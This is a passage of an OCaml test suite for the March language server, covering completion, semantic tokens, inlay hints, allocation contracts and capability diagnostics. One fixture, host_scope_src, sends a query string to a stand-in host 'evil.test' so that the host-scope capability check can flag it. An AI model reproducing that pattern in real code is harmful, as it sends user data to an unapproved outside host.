  fn page(someVar : Int) : IOList do
    ~H"<island name='Counter' props=${someVar} />"
    0
  end
end|} in
  let a = An.analyse ~filename:"t.march" ~src in
  Alcotest.(check bool) "analysis non-empty (sanity)" true
    (Hashtbl.length a.An.type_map > 0);
  let (l, c) = pos_of src "someVar} " in
  (match An.query_type_at a ~line:l ~utf16_char:c with
   | None -> Alcotest.fail "TYPE: expected Int for someVar in island props interpolation"
   | Some s -> Alcotest.(check bool) "someVar in props=${} resolves to Int"
       true (has_sub s "Int"));
  Alcotest.(check bool) "DEF: someVar in props=${} resolves"
    true (An.query_definition_at a ~line:l ~utf16_char:c <> None)

(* ------------------------------------------------------------------ *)
(* Top-level resolution vs stdlib (Phase 5 fix)                        *)
(* ------------------------------------------------------------------ *)

let test_user_symbol_wins_over_stdlib_name () =
  (* A user fn named like a stdlib one ('abs') must resolve to the USER
     definition: (1) def_map user-win over stdlib, and (2) the position scan
     must filter stdlib spans that collide on (line,col). Go-to-def on the use
     lands in the user file at the user's definition line. *)
  let src =
    "mod M do\n  fn abs(x : Int) : Int do x end\n  fn caller() : Int do abs(1) end\nend\n"
  in
  let a = analyse src in
  let (ul, uc) = pos_of src "abs(1)" in
  match An.definition_at a ~line:ul ~character:uc with
  | None -> Alcotest.fail "expected a definition for the user 'abs'"
  | Some loc ->
    let uri = Lsp.Types.DocumentUri.to_string loc.Lsp.Types.Location.uri in
    Alcotest.(check bool) "resolves to the user file, not stdlib"
      true (has_sub uri "test.march" && not (has_sub uri "stdlib"));
    let (dl, _) = pos_of src "fn abs" in
    Alcotest.(check int) "jumps to the user definition line"
      dl loc.Lsp.Types.Location.range.Lsp.Types.Range.start.Lsp.Types.Position.line

(* ------------------------------------------------------------------ *)
(* implementation / typeDefinition / documentHighlight                 *)
(* ------------------------------------------------------------------ *)

let test_implementation () =
  let src = {|mod M do
  interface Drawable(a) do
    fn draw: a -> String
  end
  type Widget = Alpha | Beta
  impl Drawable(Widget) do
    fn draw(w) do "w" end
  end
end|} in
  let a = analyse src in
  let (il, ic) = pos_of src "interface Drawable" in
  (* cursor on the interface name "Drawable" (after "interface ") *)
  let locs = An.implementation_at a ~line:il ~character:(ic + 10) in
  Alcotest.(check int) "interface resolves to its single impl" 1 (List.length locs)

let test_type_definition () =
  let src = {|mod M do
  type Widget = Alpha | Beta
  fn f(w : Widget) : Widget do w end
end|} in
  let a = analyse src in
  let (wl, wc) = pos_of src "w end" in
  let (dl, _)  = pos_of src "type Widget" in
  (match An.type_definition_at a ~line:wl ~character:wc with
   | None -> Alcotest.fail "expected a type definition for the value"
   | Some l ->
     Alcotest.(check int) "jumps to the type declaration line"
       dl l.Lsp.Types.Location.range.Lsp.Types.Range.start.Lsp.Types.Position.line)

let test_document_highlight () =
  let src = {|mod M do
  fn f() : Int do
    let x = 1
    x + x
  end
end|} in
  let a = analyse src in
  let (xl, xc) = pos_of src "x + x" in
  let hls = An.document_highlights_at a ~line:xl ~character:xc in
  Alcotest.(check int) "highlights the binding and both uses" 3 (List.length hls)

let test_completion_scoped_locals () =
  let src = {|mod M do
  fn f(alpha : Int) : Int do
    let beta = 1
    HOLE
  end
  fn g(gamma : Int) : Int do gamma end
end|} in
  let a = analyse src in
  let (hl, hc) = pos_of src "HOLE" in
  let items  = An.completions_at a ~line:hl ~character:hc in
  let labels = List.map (fun (i : Lsp.Types.CompletionItem.t) ->
      i.Lsp.Types.CompletionItem.label) items in
  let has x = List.mem x labels in
  Alcotest.(check bool) "in-scope param offered"  true  (has "alpha");
  Alcotest.(check bool) "in-scope let offered"    true  (has "beta");
  Alcotest.(check bool) "out-of-scope local hidden" false (has "gamma");
  (* Assert the PROPERTY (a local outranks a non-local), not a literal
     sortText. The literal was "0" until origin-aware ranking widened these to
     two-character bands ("00" for locals) so that symbols defined in the file
     being edited sort above imported/stdlib ones — an assertion on the exact
     string breaks on any such re-banding while telling you nothing about
     whether ordering is still correct. Clients sort lexicographically, so
     compare the way a client would. *)
  let sort_text_of label =
    let it = List.find (fun (i : Lsp.Types.CompletionItem.t) ->
        i.Lsp.Types.CompletionItem.label = label) items in
    match it.Lsp.Types.CompletionItem.sortText with
    | Some s -> s
    | None -> Alcotest.fail (label ^ ": expected a sortText")
  in
  let alpha_rank = sort_text_of "alpha" in
  (* `f` is a top-level fn in the same file: still ranked, but below locals. *)
  let f_rank = sort_text_of "f" in
  Alcotest.(check bool) "locals rank first (before same-file top-level fns)"
    true (String.compare alpha_rank f_rank < 0)

(* ------------------------------------------------------------------ *)
(* Semantic tokens: ownership modifiers + use-site fidelity           *)
(* ------------------------------------------------------------------ *)

(* Decode the LSP flat delta-encoded token array into (tokenType,
   tokenModifiers) pairs — one per 5-int group. *)
let decode_semantic_tokens (arr : int array) =
  List.init (Array.length arr / 5) (fun i -> (arr.(i*5 + 3), arr.(i*5 + 4)))

let test_semantic_tokens_linear_modifier () =
  (* A binding DECLARED linear carries the linear modifier (bit 8). *)
  let src = {|mod M do
  fn f() : Int do
    linear let x = 42
    x
  end
end|} in
  let a = analyse src in
  let toks = decode_semantic_tokens (March_lsp_lib.Server.semantic_tokens_data a) in
  Alcotest.(check bool) "a `linear let` binding is marked linear" true
    (List.exists (fun (_, m) -> m land 8 <> 0) toks)

let test_semantic_tokens_affine_modifier () =
  (* A binding DECLARED affine carries the affine modifier (bit 16). *)
  let src = {|mod M do
  fn f() : Int do
    affine let x = 42
    x
  end
end|} in
  let a = analyse src in
  let toks = decode_semantic_tokens (March_lsp_lib.Server.semantic_tokens_data a) in
  Alcotest.(check bool) "an `affine let` binding is marked affine" true
    (List.exists (fun (_, m) -> m land 16 <> 0) toks)

let test_semantic_tokens_always_linear_type () =
  (* A parameter whose type is declared `always_linear type` is linear with no
     per-site annotation — the modifier must follow the type, not the syntax. *)
  let src = {|mod M do
  always_linear type Handle = Handle(Int)
  fn use_it(h : Handle) : Int do
    match h do
      Handle(n) -> n
    end
  end
end|} in
  let a = analyse src in
  let toks = decode_semantic_tokens (March_lsp_lib.Server.semantic_tokens_data a) in
  Alcotest.(check bool) "an always_linear-typed param is marked linear" true
    (List.exists (fun (_, m) -> m land 8 <> 0) toks)

let test_semantic_tokens_plain_binding_not_linear () =
  (* REGRESSION WITNESS. The modifier used to be derived from USE COUNTS, so an
     ordinary binding mentioned exactly once was painted `linear` and one never
     mentioned was painted `affine`. Neither is a linearity claim the compiler
     makes, and asserting one in the editor misrepresents the guarantee the
     reader is there to check. Both bindings below are unrestricted.

     The token-count assertion is load-bearing: if the embedded source ever
     stops parsing, the analysis silently yields NO tokens and the two
     "not marked" checks would pass vacuously. *)
  let src = {|mod M do
  fn f() : Int do
    let used_once = 42
    let never_used = 7
    used_once
  end
end|} in
  let a = analyse src in
  let toks = decode_semantic_tokens (March_lsp_lib.Server.semantic_tokens_data a) in
  Alcotest.(check bool) "analysis produced tokens (guards against vacuous pass)"
    true (List.length toks > 0);
  Alcotest.(check bool) "a once-used plain binding is NOT marked linear" false
    (List.exists (fun (_, m) -> m land 8 <> 0) toks);
  Alcotest.(check bool) "an unused plain binding is NOT marked affine" false
    (List.exists (fun (_, m) -> m land 16 <> 0) toks)

let test_semantic_tokens_use_site_ctor_fidelity () =
  (* The two declarations Red/Green produce 2 enumMember tokens; the use
     site of `Red` must add a 3rd (tagged enumMember, not variable). *)
  let src = {|mod M do
  type Color = Red | Green
  fn f() : Color do Red end
end|} in
  let a = analyse src in
  let toks = decode_semantic_tokens (March_lsp_lib.Server.semantic_tokens_data a) in
  let enum_count = List.length (List.filter (fun (t, _) -> t = 3) toks) in
  Alcotest.(check bool) "constructor use site tagged enumMember (decls + use)"
    true (enum_count >= 3)

(* ------------------------------------------------------------------ *)
(* FBIP performance inlay hints (reused / copied)                      *)
(* ------------------------------------------------------------------ *)

let inlay_labels a =
  let range = Lsp.Types.Range.create
      ~start:(Lsp.Types.Position.create ~line:0 ~character:0)
      ~end_:(Lsp.Types.Position.create ~line:1000 ~character:0) in
  List.filter_map (fun (h : Lsp.Types.InlayHint.t) ->
      match h.Lsp.Types.InlayHint.label with `String s -> Some s | _ -> None)
    (An.inlay_hints_for a range)

let test_inlay_reuse_hint () =
  (* `p` is an allocation (P(1,2)) consumed exactly once → FBIP reuse candidate. *)
  let src = {|mod M do
  type P = P(Int, Int)
  fn f() : Int do
    let p = P(1, 2)
    match p do
      P(a, b) -> a + b
    end
  end
end|} in
  let a = analyse src in
  Alcotest.(check bool) "single-use allocation gets a reuse inlay" true
    (List.exists (str_contains ~sub:"reused") (inlay_labels a))

let test_inlay_no_reuse_for_scalar () =
  (* A scalar binding (no allocation) must NOT get a reuse hint. *)
  let src = {|mod M do
  fn f() : Int do
    let x = 42
    x
  end
end|} in
  let a = analyse src in
  Alcotest.(check bool) "scalar binding has no reuse inlay" false
    (List.exists (str_contains ~sub:"reused") (inlay_labels a))

let test_inlay_copy_hint_wiring () =
  (* Every detected send-copy insight must surface as a 'copied' inlay.
     Vacuously holds when type resolution doesn't fire (sandbox), but guards
     the wiring whenever it does. *)
  let src = {|mod M do
  fn do_send(pid: Pid(W), items: List(Int)) : Unit do
    send(pid, items)
  end
end|} in
  let a = analyse src in
  let send_copies =
    List.length (List.filter (fun (pi : An.perf_insight) ->
        match pi.An.pi_kind with An.ActorSendCopy _ -> true | _ -> false)
      a.An.perf_insights) in
  let copied =
    List.length (List.filter (str_contains ~sub:"copied") (inlay_labels a)) in
  Alcotest.(check bool) "send-copies surfaced as inlays" true (copied >= send_copies)

(* ------------------------------------------------------------------ *)
(* Parameter-name inlay hints at call sites                            *)
(* ------------------------------------------------------------------ *)

(* Collect (label, line, character) for every Parameter-kind inlay hint. *)
let param_hints ?(param_names = true) a =
  let range = Lsp.Types.Range.create
      ~start:(Lsp.Types.Position.create ~line:0 ~character:0)
      ~end_:(Lsp.Types.Position.create ~line:1000 ~character:0) in
  List.filter_map (fun (h : Lsp.Types.InlayHint.t) ->
      match h.Lsp.Types.InlayHint.kind, h.Lsp.Types.InlayHint.label with
      | Some Lsp.Types.InlayHintKind.Parameter, `String s ->
        Some (s, h.position.line, h.position.character)
      | _ -> None)
    (An.inlay_hints_for ~param_names a range)

let test_param_hint_two_arg_call () =
  (* A 2-arg user call emits both `name:` hints, in order. *)
  let src = {|mod M do
  fn rect(width: Int, height: Int) : Int do width * height end
  fn caller() : Int do
    rect(10, 20)
  end
end|} in
  let a = analyse src in
  let labels = List.map (fun (s, _, _) -> s) (param_hints a) in
  Alcotest.(check bool) "width: hint present" true (List.mem "width:" labels);
  Alcotest.(check bool) "height: hint present" true (List.mem "height:" labels)

let test_param_hint_positions_at_arg_start () =
  (* Hints land at the START column of each argument expression. *)
  let src = {|mod M do
  fn rect(width: Int, height: Int) : Int do width * height end
  fn caller() : Int do
    rect(10, 20)
  end
end|} in
  let a = analyse src in
  let hs = param_hints a in
  (* "    rect(10, 20)" — 0-indexed: '1' of "10" at col 9, '2' of "20" at col 13. *)
  let width_pos = List.find_opt (fun (s, _, _) -> s = "width:") hs in
  let height_pos = List.find_opt (fun (s, _, _) -> s = "height:") hs in
  (match width_pos with
   | Some (_, _, c) -> Alcotest.(check int) "width: at arg start col" 9 c
   | None -> Alcotest.fail "missing width: hint");
  (match height_pos with
   | Some (_, _, c) -> Alcotest.(check int) "height: at arg start col" 13 c
   | None -> Alcotest.fail "missing height: hint")

let test_param_hint_suppress_redundant_identifier () =
  (* foo(width) where the var IS named width is redundant → suppressed.
     The second arg (a literal) keeps its hint. *)
  let src = {|mod M do
  fn rect(width: Int, height: Int) : Int do width * height end
  fn caller(width: Int) : Int do
    rect(width, 20)
  end
end|} in
  let a = analyse src in
  let labels = List.map (fun (s, _, _) -> s) (param_hints a) in
  Alcotest.(check bool) "redundant width: suppressed" false
    (List.mem "width:" labels);
  Alcotest.(check bool) "non-redundant height: kept" true
    (List.mem "height:" labels)

let test_param_hint_suppress_single_arg () =
  (* Single-argument calls add no value → suppressed. *)
  let src = {|mod M do
  fn inc(value: Int) : Int do value + 1 end
  fn caller() : Int do
    inc(41)
  end
end|} in
  let a = analyse src in
  let labels = List.map (fun (s, _, _) -> s) (param_hints a) in
  Alcotest.(check bool) "single-arg hint suppressed" false
    (List.mem "value:" labels)

let test_param_hint_toggle_off () =
  (* With param_names:false the hints disappear entirely. *)
  let src = {|mod M do
  fn rect(width: Int, height: Int) : Int do width * height end
  fn caller() : Int do
    rect(10, 20)
  end
end|} in
  let a = analyse src in
  let labels = List.map (fun (s, _, _) -> s) (param_hints ~param_names:false a) in
  Alcotest.(check int) "no parameter hints when toggled off" 0
    (List.length labels)

let test_param_hint_nested_in_cond () =
  (* A call nested inside an `if` branch body still gets parameter-name hints.
     Exercises the generic iter_expr traversal over the EIf form. *)
  let src = {|mod M do
  fn rect(width: Int, height: Int) : Int do width * height end
  fn caller(flag: Bool) : Int do
    if flag do
      rect(10, 20)
    else
      0
    end
  end
end|} in
  let a = analyse src in
  let labels = List.map (fun (s, _, _) -> s) (param_hints a) in
  Alcotest.(check bool) "width: hint inside if branch" true
    (List.mem "width:" labels);
  Alcotest.(check bool) "height: hint inside if branch" true
    (List.mem "height:" labels)

let test_param_hint_map_cached () =
  (* The param-name map is precomputed once and stored on the analysis record;
     repeated inlay-hint requests read the same cached table (identity-equal). *)
  let src = {|mod M do
  fn rect(width: Int, height: Int) : Int do width * height end
  fn caller() : Int do
    rect(10, 20)
  end
end|} in
  let a = analyse src in
  Alcotest.(check bool) "cached param_name_map has rect entry" true
    (Option.is_some (Hashtbl.find_opt a.March_lsp_lib.Analysis.param_name_map "rect"));
  (* Two requests yield identical labels, reusing the cached map. *)
  let labels1 = List.map (fun (s, _, _) -> s) (param_hints a) in
  let labels2 = List.map (fun (s, _, _) -> s) (param_hints a) in
  Alcotest.(check (list string)) "stable hints across requests" labels1 labels2

let test_param_hint_config_toggle_parse () =
  let parse = March_lsp_lib.Server.param_name_hints_from_settings in
  let nested =
    `Assoc [("march", `Assoc [("inlayHints",
      `Assoc [("parameterNames", `Bool false)])])] in
  Alcotest.(check (option bool)) "reads fully-qualified setting" (Some false)
    (parse nested);
  let stripped =
    `Assoc [("inlayHints", `Assoc [("parameterNames", `Bool true)])] in
  Alcotest.(check (option bool)) "reads prefix-stripped setting" (Some true)
    (parse stripped);
  Alcotest.(check (option bool)) "absent setting is None" None
    (parse (`Assoc [("other", `Int 1)]))

(* ------------------------------------------------------------------ *)
(* documentHighlight Read/Write kinds                                  *)
(* ------------------------------------------------------------------ *)

let test_document_highlight_read_write_kinds () =
  let src = {|mod M do
  fn f() : Int do
    let x = 1
    x + x
  end
end|} in
  let a = analyse src in
  let (xl, xc) = pos_of src "x + x" in
  let hls = An.document_highlights_at a ~line:xl ~character:xc in
  let kind_count k =
    List.length (List.filter (fun (h : Lsp.Types.DocumentHighlight.t) ->
        h.Lsp.Types.DocumentHighlight.kind = Some k) hls) in
  Alcotest.(check int) "binding site is a Write" 1
    (kind_count Lsp.Types.DocumentHighlightKind.Write);
  Alcotest.(check int) "both use sites are Reads" 2
    (kind_count Lsp.Types.DocumentHighlightKind.Read)

let test_tag_pair_highlight () =
  let src = {|mod M do
  fn page() : IOList do
    ~H"<div><span>x</span></div>"
  end
end|} in
  let a = analyse src in
  (* cursor on the 'd' of the opening <div>: pos_of "<div>" gives col of '<',
     +1 moves onto 'd' which is inside the open-tag name span *)
  let (l, c) = pos_of src "<div>" in
  let hls = An.document_highlights_at a ~line:l ~character:(c + 1) in
  Alcotest.(check int) "open + close div highlighted" 2 (List.length hls)


(* ------------------------------------------------------------------ *)
(* @[no_alloc] allocation contracts (specs/2026-09-03-...-design.md)   *)
(* ------------------------------------------------------------------ *)

let no_alloc_fail_src = {|mod Test do
  ptype Box = Box(Int, String)
  fn first(b : Box) : Int do
    match b do
      Box(x, _) -> x
    end
  end
  @[no_alloc]
  fn bump(b : Box) : Int do
    match b do
      Box(x, y) ->
        let updated = Box(x + 1, y)
        let old_x = first(b)
        first(updated) + old_x
    end
  end
  fn main() : Int do bump(Box(1, "two")) end
end|}

(** A failing contract is reported at the function's NAME span, with the same
    text the build prints. *)
let test_no_alloc_diagnostic_at_name_span () =
  let a = An.run_tir_pass (analyse no_alloc_fail_src) in
  let (line, col) = pos_of no_alloc_fail_src "bump(b : Box) : Int" in
  match List.find_opt (fun (d : Lsp.Types.Diagnostic.t) ->
      match d.message with
      | `String s -> contains_sub s "is marked @[no_alloc] but allocates"
      | _ -> false) a.An.diagnostics with
  | None -> Alcotest.fail "expected the @[no_alloc] diagnostic"
  | Some d ->
    Alcotest.(check int) "line" line d.range.start.line;
    Alcotest.(check int) "column" col d.range.start.character;
    Alcotest.(check bool) "severity is Error" true
      (d.severity = Some Lsp.Types.DiagnosticSeverity.Error)

let no_alloc_ok_src = {|mod Test do
  ptype Box = Box(Int, String)
  @[no_alloc]
  fn bump(b : Box) : Box do
    match b do
      Box(x, y) -> Box(x + 1, y)
    end
  end
  fn main() : Int do
    match bump(Box(1, "two")) do
      Box(x, _) -> x
    end
  end
end|}

(** A holding contract shows a `✓ no_alloc` lens; a failing one shows none
    (its diagnostic already covers it). *)
let test_no_alloc_lens_when_contract_holds () =
  let a = An.run_tir_pass (analyse no_alloc_ok_src) in
  (* Non-vacuity: if the contract does NOT hold in the LSP's pipeline the lens
     is correctly absent, and the assertion below would be testing the wrong
     thing — so name the diagnostics that fired. *)
  let msgs = List.filter_map (fun (d : Lsp.Types.Diagnostic.t) ->
      match d.message with `String s -> Some s | _ -> None) a.An.diagnostics in
  if List.exists (fun m -> contains_sub m "no_alloc") msgs then
    Alcotest.failf "contract should hold here, but the LSP reported: %s"
      (String.concat " | " msgs);
  Alcotest.(check bool) "lens present" true
    (List.exists (fun (cl : An.code_lens_item) ->
         contains_sub cl.An.cl_title "\xe2\x9c\x93 no_alloc") a.An.code_lens_items);
  let b = An.run_tir_pass (analyse no_alloc_fail_src) in
  Alcotest.(check bool) "no lens on a failing contract" false
    (List.exists (fun (cl : An.code_lens_item) ->
         contains_sub cl.An.cl_title "\xe2\x9c\x93 no_alloc") b.An.code_lens_items)

let quickfix_src = {|mod Test do
  ptype Box = Box(Int, String)
  fn bump(b : Box) : Box do
    match b do
      Box(x, y) -> Box(x + 1, y)
    end
  end
  fn add(a : Int, b : Int) : Int do a + b end
  fn main() : Int do
    match bump(Box(1, "two")) do
      Box(x, _) -> x + add(1, 2)
    end
  end
end|}

(** Offered on a verified-clean function that reuses in place (the default
    generation scope), not on one with nothing to protect. *)
let test_no_alloc_quickfix_offered_on_reuse () =
  let a = An.run_tir_pass (analyse quickfix_src) in
  let (line, col) = pos_of quickfix_src "bump(b : Box)" in
  let acts = An.code_actions_at a ~line ~character:col () in
  match List.find_opt (fun (ca : Lsp.Types.CodeAction.t) ->
      ca.title = "Add `@[no_alloc]`") acts with
  | None -> Alcotest.fail "expected the 'Add `@[no_alloc]`' code action"
  | Some ca ->
    (match ca.edit with
     | Some { changes = Some [ (_, [ e ]) ]; _ } ->
       Alcotest.(check string) "inserts the hard form" "@[no_alloc]\n  " e.newText;
       Alcotest.(check int) "on the declaration's line" line e.range.start.line;
       Alcotest.(check int) "at the declaration's column" 2 e.range.start.character
     | _ -> Alcotest.fail "expected exactly one insert edit")

let test_no_alloc_quickfix_not_offered_without_reuse () =
  let a = An.run_tir_pass (analyse quickfix_src) in
  let (line, col) = pos_of quickfix_src "add(a : Int" in
  Alcotest.(check bool) "not offered on a plain scalar fn" false
    (List.exists (fun (ca : Lsp.Types.CodeAction.t) -> ca.title = "Add `@[no_alloc]`")
       (An.code_actions_at a ~line ~character:col ()))

(* @[no_alloc(transient)]: the same three surfaces, for the weaker form.  The
   lens names the form so the two contracts can be told apart at a glance, and
   the quick fix offers whichever form actually holds. *)

let transient_ok_src = {|mod Test do
  ptype Box = Box(Int, String)
  @[no_alloc(transient)]
  fn width(i : Int) : Int do
    let b = Box(i, "n")
    match b do
      Box(_, s) -> String.byte_size(s)
    end
  end
  fn main() : Int do width(1) end
end|}

let test_transient_lens_names_the_form () =
  let a = An.run_tir_pass (analyse transient_ok_src) in
  let msgs = List.filter_map (fun (d : Lsp.Types.Diagnostic.t) ->
      match d.message with `String s -> Some s | _ -> None) a.An.diagnostics in
  if List.exists (fun m -> contains_sub m "no_alloc") msgs then
    Alcotest.failf "the transient contract should hold here, but the LSP reported: %s"
      (String.concat " | " msgs);
  Alcotest.(check bool) "lens says which form holds" true
    (List.exists (fun (cl : An.code_lens_item) ->
         contains_sub cl.An.cl_title "no_alloc(transient)") a.An.code_lens_items)

let transient_fail_src = {|mod Test do
  ptype Box = Box(Int, String)
  @[no_alloc(transient)]
  fn make(i : Int) : Box do Box(i, "n") end
  fn main() : Int do
    match make(1) do
      Box(x, _) -> x
    end
  end
end|}

let test_transient_diagnostic_at_name_span () =
  let a = An.run_tir_pass (analyse transient_fail_src) in
  let (line, col) = pos_of transient_fail_src "make(i : Int) : Box" in
  match List.find_opt (fun (d : Lsp.Types.Diagnostic.t) ->
      match d.message with
      | `String s -> contains_sub s "is marked @[no_alloc(transient)] but retains"
      | _ -> false) a.An.diagnostics with
  | None -> Alcotest.fail "expected the @[no_alloc(transient)] diagnostic"
  | Some d ->
    Alcotest.(check int) "line" line d.range.start.line;
    Alcotest.(check int) "column" col d.range.start.character

let test_no_alloc_candidates_are_this_file_only () =
  let a = An.run_tir_pass (analyse quickfix_src) in
  Alcotest.(check bool) "candidates exist (guards vacuity)" true
    (a.An.no_alloc_candidates <> []);
  Alcotest.(check bool) "no stdlib or dependency function is a candidate" true
    (List.for_all (fun (_, (sp : Ast.span), _, _) -> sp.Ast.file = a.An.filename)
       a.An.no_alloc_candidates)

(* A @[no_alloc] function calling a function from ANOTHER module of the same
   forge project.  The TIR pass used to lower only the open file, so the
   callee was an unknown external and the editor reported "calls through an
   unknown closure" while `forge build` (whole program) accepted it.  Seen in
   Strata (lib/strata/chunk.march `get` calling `Strata.Coord.index`). *)
let noalloc_xmod_project ~(coord_body : string) : string * string * string =
  let base = Filename.temp_file "march_lsp_noalloc_xmod_" "" in
  Sys.remove base;
  Sys.mkdir base 0o755;
  Sys.mkdir (Filename.concat base "lib") 0o755;
  let write rel content =
    let oc = open_out (Filename.concat base rel) in
    output_string oc content; close_out oc in
  write "forge.toml" "[package]\nname=\"nax\"\nversion=\"0.1.0\"\ntype=\"lib\"\n[deps]\n";
  write "lib/coord.march"
    (Printf.sprintf "mod Coord do\n  fn index(x : Int, y : Int, z : Int) : Int do\n    %s\n  end\nend\n"
       coord_body);
  let chunk_src =
    "mod Chunk do\n\
    \  @[no_alloc]\n\
    \  fn get(x : Int, y : Int, z : Int) : Int do\n\
    \    Coord.index(x, y, z) + 1\n\
    \  end\n\
     end\n" in
  let chunk = Filename.concat base "lib/chunk.march" in
  write "lib/chunk.march" chunk_src;
  (base, chunk, chunk_src)

let no_alloc_msgs (a : An.t) =
  List.filter_map (fun (d : Lsp.Types.Diagnostic.t) ->
      match d.message with
      | `String s when contains_sub s "no_alloc" -> Some s
      | _ -> None) a.An.diagnostics

let test_no_alloc_cross_module_call_holds () =
  let (_root, chunk, src) =
    noalloc_xmod_project ~coord_body:"x + y * 32 + z * 1024" in
  let a = An.run_tir_pass (An.analyse ~filename:chunk ~src) in
  (match no_alloc_msgs a with
   | [] -> ()
   | ms -> Alcotest.failf "contract holds (forge build accepts it), but the LSP \
                           reported: %s" (String.concat " | " ms));
  Alcotest.(check bool) "\xe2\x9c\x93 no_alloc lens present" true
    (List.exists (fun (cl : An.code_lens_item) ->
         contains_sub cl.An.cl_title "\xe2\x9c\x93 no_alloc") a.An.code_lens_items)

(* The other direction, and the cache: the same open-file text, with the
   imported callee now allocating, must be judged afresh (the TIR memo is not
   keyed on the open file's text alone) and rejected, as the build rejects it. *)
let test_no_alloc_cross_module_callee_change_rechecked () =
  let (root, chunk, src) =
    noalloc_xmod_project ~coord_body:"x + y * 32 + z * 1024" in
  let a = An.run_tir_pass (An.analyse ~filename:chunk ~src) in
  Alcotest.(check (list string)) "holds first" [] (no_alloc_msgs a);
  let oc = open_out (Filename.concat root "lib/coord.march") in
  output_string oc
    "mod Coord do\n  fn index(x : Int, y : Int, z : Int) : Int do\n    \
     List.length([x, y, z])\n  end\nend\n";
  close_out oc;
  let b = An.run_tir_pass (An.analyse ~filename:chunk ~src) in
  Alcotest.(check bool) "allocating callee is now reported" true
    (no_alloc_msgs b <> [])

(* ------------------------------------------------------------------ *)
(* Capability checks in the editor (ocap phase 3)                      *)
(* ------------------------------------------------------------------ *)

let cap_codes (a : An.t) =
  List.filter_map (fun (d : Lsp.Types.Diagnostic.t) ->
      match d.code with
      | Some (`String c) when String.length c >= 4 && String.sub c 0 4 = "cap_" ->
        Some (match String.index_opt c ':' with
            | Some i -> String.sub c 0 i
            | None -> c)
      | _ -> None) a.An.diagnostics

let ceiling_stdlib_src = {|
mod Main do
  needs IO.Console, IO.FileRead
  mod Dep do
    needs IO.Console
    fn slurp(p : String) : String do
      match Authority.must(File.read(p)) do
        Ok(s) -> s
        Err(_) -> "none"
      end
    end
  end
  fn main() needs IO.Console, IO.FileRead do
    println(Dep.slurp("/nonexistent"))
  end
end
|}

let host_scope_src = {|
mod Main do
  needs IO.NetConnect, IO.Console
  mod A do
    needs IO.NetConnect("example.com")
    fn go(q : String) : String do
      match HttpTransport.simple_get("http://evil.test/" ++ q) do
        Ok(_) -> "ok"
        Err(_) -> "err"
      end
    end
  end
  fn main() needs IO.NetConnect, IO.Console do
    println(A.go("q"))
  end
end
|}

(** The stdlib-mediated ceiling, as `march --check` reports it: from the
    background TIR pass (it is judged on lowered TIR, not by the edit-time
    typecheck). *)
let test_tir_pass_reports_stdlib_mediated_ceiling () =
  let a = analyse ceiling_stdlib_src in
  Alcotest.(check (list string)) "nothing before the TIR pass" [] (cap_codes a);
  Alcotest.(check (list string)) "cap_ceiling after it" [ "cap_ceiling" ]
    (cap_codes (An.run_tir_pass a))

(** Host scopes are judged on lowered TIR: the background TIR pass. *)
let test_tir_pass_reports_host_scope () =
  let a = analyse host_scope_src in
  Alcotest.(check (list string)) "nothing before the TIR pass" [] (cap_codes a);
  Alcotest.(check (list string)) "cap_host_scope after it" [ "cap_host_scope" ]
    (cap_codes (An.run_tir_pass a))

(** The module-end capability checks `march --check` runs reach the editor at
    edit time, with no TIR pass: a function's `needs` bound ([cap_bound]) and
    `main`'s grant ([cap_grant_exceeded]).  Their accept twins, and a program
    with no IO at all, stay clean. *)
let fn_bound_src bound =
  Printf.sprintf
    {|mod Main do
  needs IO.Console
  fn f(s : String) : Unit needs %s do Authority.ignore(println(s)) end
  fn main() needs IO.Console do f("hi") end
end
|}
    bound

let main_grant_src grant =
  Printf.sprintf
    {|mod Main do
  needs IO.Console
  needs IO.FileWrite
  fn greet(name : String) : () do
    match Authority.must(File.write("/nonexistent/cap_parity", name)) do
      Ok(_)  -> Authority.ignore(println("hello " ++ name))
      Err(_) -> Authority.ignore(println("hello anyway"))
    end
  end
  fn main() : () needs %s do
    greet("march")
  end
end
|}
    grant

let test_edit_time_module_end_cap_checks () =
  Alcotest.(check (list string)) "cap_bound" [ "cap_bound" ] (cap_codes (analyse (fn_bound_src "()")));
  Alcotest.(check (list string)) "cap_bound accept twin" []
    (cap_codes (analyse (fn_bound_src "IO.Console")));
  Alcotest.(check (list string)) "cap_grant_exceeded" [ "cap_grant_exceeded" ]
    (cap_codes (analyse (main_grant_src "IO.Console")));
  Alcotest.(check (list string)) "grant accept twin" []
    (cap_codes (analyse (main_grant_src "IO.Console, IO.FileWrite")));
  let pure = analyse "mod Main do\n  fn add(a : Int, b : Int) : Int do a + b end\n  fn main() do add(1, 2) end\nend\n" in
  Alcotest.(check (list string)) "an IO-free program has no cap diagnostic" [] (cap_codes pure);
  Alcotest.(check int) "and no error" 0 (count_errors pure)

(** Running the pass twice publishes the finding once. *)
let test_tir_pass_does_not_duplicate_ceiling () =
  Alcotest.(check (list string)) "one cap_ceiling" [ "cap_ceiling" ]
    (cap_codes (An.run_tir_pass (An.run_tir_pass (analyse ceiling_stdlib_src))))

(* `march check --library` parity: a file under a `type = "lib"` package's
   lib/ shows `capture_bare_callback`; the same file in an app does not. *)
let bare_callback_diags ~(ptype : string) : string list =
  let base = Filename.temp_file "march_lsp_library_" "" in
  Sys.remove base;
  Sys.mkdir base 0o755;
  Sys.mkdir (Filename.concat base "lib") 0o755;
  let write rel content =
    let oc = open_out (Filename.concat base rel) in
    output_string oc content; close_out oc in
  write "forge.toml"
    (Printf.sprintf "[package]\nname=\"lbc\"\nversion=\"0.1.0\"\ntype=\"%s\"\n[deps]\n" ptype);
  let src = "mod Lbc do\n  fn each(xs : List(Int), f : Int -> Int) : List(Int) do\n    List.map(xs, f)\n  end\nend\n" in
  let file = Filename.concat base "lib/lbc.march" in
  write "lib/lbc.march" src;
  let a = An.analyse ~filename:file ~src in
  List.filter_map (fun (d : Lsp.Types.Diagnostic.t) ->
      match d.message with
      | `String s when contains_sub s "captures nothing" || contains_sub s "bare" -> Some s
      | _ -> None) a.An.diagnostics

let test_library_bare_callback_shown () =
  Alcotest.(check bool) "a lib package's file is warned" true (bare_callback_diags ~ptype:"lib" <> []);
  Alcotest.(check (list string)) "an app's file is not" [] (bare_callback_diags ~ptype:"app")

(* The resolver's errors reach the editor (2026-12-13): before, the LSP
   dropped them, so an unresolved import or, under dependency grants, a
   module defined on two sides ([dep_module_conflict]) showed nothing while
   `march --check` rejected the file. *)
let diag_strings (a : An.t) =
  List.filter_map (fun (d : Lsp.Types.Diagnostic.t) ->
      match d.message with `String s -> Some s | _ -> None) a.An.diagnostics

let test_resolver_unresolved_import_shown () =
  let dir = Filename.temp_dir "march_lsp_resolve_" "" in
